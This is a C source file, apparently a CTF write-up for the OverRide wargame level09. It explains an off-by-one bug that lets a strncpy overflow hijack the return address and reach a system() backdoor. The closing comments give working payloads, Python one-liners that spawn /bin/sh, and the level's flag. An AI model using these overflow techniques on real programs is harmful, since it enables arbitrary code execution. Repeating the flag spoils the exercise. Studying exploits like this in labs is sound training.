/*
 * OverRide - Level 09
 * Reconstructed C source from assembly analysis
 * 
 * Vulnerability: Off-by-one in set_username() leads to stack buffer overflow
 * Exploit: Corrupt len_message via username, then use strncpy to overwrite return address
 */

#include <stdio.h>
#include <string.h>
#include <stdlib.h>

/*
 * Memory layout of msg_struct (total: 192 bytes = 0xC0)
 * 
 * Offset  Size    Field
 * 0x00    140     message[140]
 * 0x8C    40      username[40]
 * 0xB4    4       len_message (int)
 * 0xB8    8       padding (alignment)
 * 0xC0    8       saved RBP (from handle_msg)
 * 0xC8    8       return address (TARGET!)
 * 
 * Total from message[0] to return address: 200 bytes (0xC8)
 */
struct msg_struct {
    char message[140];      /* 0x00 - 0x8B */
    char username[40];      /* 0x8C - 0xB3 */
    int  len_message;       /* 0xB4 - 0xB7 */
    /* 8 bytes padding for alignment: 0xB8 - 0xBF */
    /* saved RBP: 0xC0 - 0xC7 */
    /* return address: 0xC8 - 0xCF */
};

/*
 * secret_backdoor - The "win" function
 * Reads a command from stdin and executes it via system()
 * Address: 0x000055555555488c (when ASLR is disabled)
 */
void secret_backdoor(void)
{
    char buffer[128];       /* rbp-0x80 */

    /* Read command from stdin */
    fgets(buffer, 128, stdin);

    /* Execute the command - THIS IS OUR GOAL */
    system(buffer);
}

/*
 * set_username - VULNERABLE FUNCTION
 * 
 * BUG: Off-by-one error in the loop condition.
 * The loop uses 'i <= 40' instead of 'i < 40', allowing 41 writes
 * (indices 0 through 40) into a 40-byte array (indices 0-39).
 * 
 * When i=40, the write goes to username[40], which is actually
 * the first byte of len_message (offset 0xB4 from struct start).
 * 
 * This allows us to corrupt len_message with any value 0-255.
 */
void set_username(struct msg_struct *msg)
{
    char buffer[128];       /* Local buffer: rbp-0x90 */
    int i;                  /* Loop counter: rbp-0x4 */

    /* Clear local buffer */
    memset(buffer, 0, 128);

    /* Prompt user */
    puts(">: Msg @Unix-Dude");
    printf(">>: ");

    /* Read username from stdin (up to 128 bytes) */
    fgets(buffer, 128, stdin);

    /* 
     * VULNERABLE LOOP:
     * Condition: i <= 40 (0x28) 
     * This allows 41 iterations: i = 0, 1, 2, ..., 40
     * But username[] only has 40 bytes (indices 0-39)
     * 
     * When i=40:
     *   msg->username[40] = buffer[40]
     *   But username[40] is at offset 0x8C + 40 = 0xB4
     *   That's the start of msg->len_message!
     * 
     * So we can set len_message to any value (0-255) by controlling
     * the 41st character of our username input.
     */
    for (i = 0; i <= 40; i++) {
        if (buffer[i] == '\0')
            break;
        msg->username[i] = buffer[i];
    }

    /* Print welcome message - username might not be null-terminated if 40 chars */
    printf(">: Welcome, %s", msg->username);
}

/*
 * set_msg - SECOND VULNERABLE FUNCTION
 * 
 * Uses msg->len_message as the copy length for strncpy().
 * If len_message was corrupted by set_username(), this becomes
 * an unbounded copy, overflowing msg->message into adjacent memory.
 */
void set_msg(struct msg_struct *msg)
{
    char buffer[1024];      /* Large local buffer: rbp-0x400 */

    /* Clear local buffer */
    memset(buffer, 0, 1024);

    /* Prompt user */
    puts(">: Msg @Unix-Dude");
    printf(">>: ");

    /* Read message from stdin (up to 1024 bytes) */
    fgets(buffer, 1024, stdin);

    /*
     * DANGEROUS COPY:
     * If len_message was corrupted to a large value (e.g., 255),
     * this copies 255 bytes into msg->message[140].
     * 
     * Overflow chain:
     * - 140 bytes fill message[]
     * - Next 40 bytes overflow into username[]
     * - Next 4 bytes overflow into len_message
     * - Next 8 bytes overflow into padding
     * - Next 8 bytes overflow into saved RBP
     * - Next 8 bytes OVERWRITE RETURN ADDRESS!
     * 
     * Total to reach return address: 200 bytes
     * Total to overwrite return address: 208 bytes (200 + 8)
     */
    strncpy(msg->message, buffer, msg->len_message);
}

/*
 * handle_msg - Orchestrates the vulnerable functions
 * 
 * Allocates msg_struct on stack (192 bytes = 0xC0)
 * Sets default len_message = 140 (0x8C)
 * Calls set_username() then set_msg()
 */
void handle_msg(void)
{
    struct msg_struct mail;     /* rbp-0xC0, 192 bytes */

    /* Zero out username field (40 bytes) */
    memset(&mail.username, 0, 40);

    /* Set default message length to 140 */
    mail.len_message = 140;

    /* Call vulnerable functions */
    set_username(&mail);
    set_msg(&mail);

    puts(">: Msg sent!");
}

/*
 * main - Entry point
 */
int main(void)
{
    /* Print banner */
    puts("--------------------------------------------\n"
         "|   ~Welcome to l33t-m$n ~    v1337        |\n"
         "--------------------------------------------");

    /* Call vulnerable function */
    handle_msg();

    return 0;
}

/*
 * ============================================================================
 * EXPLOIT EXPLANATION
 * ============================================================================
 * 
 * The exploit works in two stages:
 * 
 * STAGE 1: Corrupt len_message via off-by-one
 * -------------------------------------------
 * Input to username prompt:
 *   "A" * 40 + "\xff"
 * 
 * - 40 'A's fill the username array completely
 * - The 41st byte (\xff = 255) overwrites len_message
 * - Now len_message = 255 instead of 140
 * 
 * STAGE 2: Overflow message buffer via corrupted strncpy length
 * --------------------------------------------------------------
 * Input to message prompt:
 *   "A" * 200 + "\x8c\x48\x55\x55\x55\x55\x00\x00"
 * 
 * - With len_message=255, strncpy copies 255 bytes
 * - "A" * 200 fills from message[0] up to the return address
 * - The 8 bytes overwrite the return address with secret_backdoor address
 *   (0x000055555555488c in little-endian)
 * 
 * STAGE 3: Execute secret_backdoor
 * ----------------------------------
 * When handle_msg() returns, it jumps to secret_backdoor()
 * secret_backdoor() reads from stdin and calls system()
 * We send "/bin/sh" to get a shell
 * 
 * ============================================================================
 * FULL EXPLOIT COMMAND
 * ============================================================================
 * 
 * Method 1 (Direct offset calculation):
 * (python -c 'print("A" * 40 + "\xff" + "\n" + "A" * 200 + "\x8c\x48\x55\x55\x55\x55\x00\x00" + "\n" + "/bin/sh")'; cat) | ./level09
 * 
 * Method 2 (Structural analysis):
 * python -c "print 'A'*40 + '\xd0'" > /tmp/payload
 * python -c "print 'B'*200 + '\x00\x00\x55\x55\x55\x55\x48\x8c'[::-1]" >> /tmp/payload
 * (cat /tmp/payload; cat) | ./level09
 * 
 * ============================================================================
 * FLAG
 * ============================================================================
 * j4AunAPDXaJxxWjYEUxpanmvSgRDV3tpA5BEaBuE
 */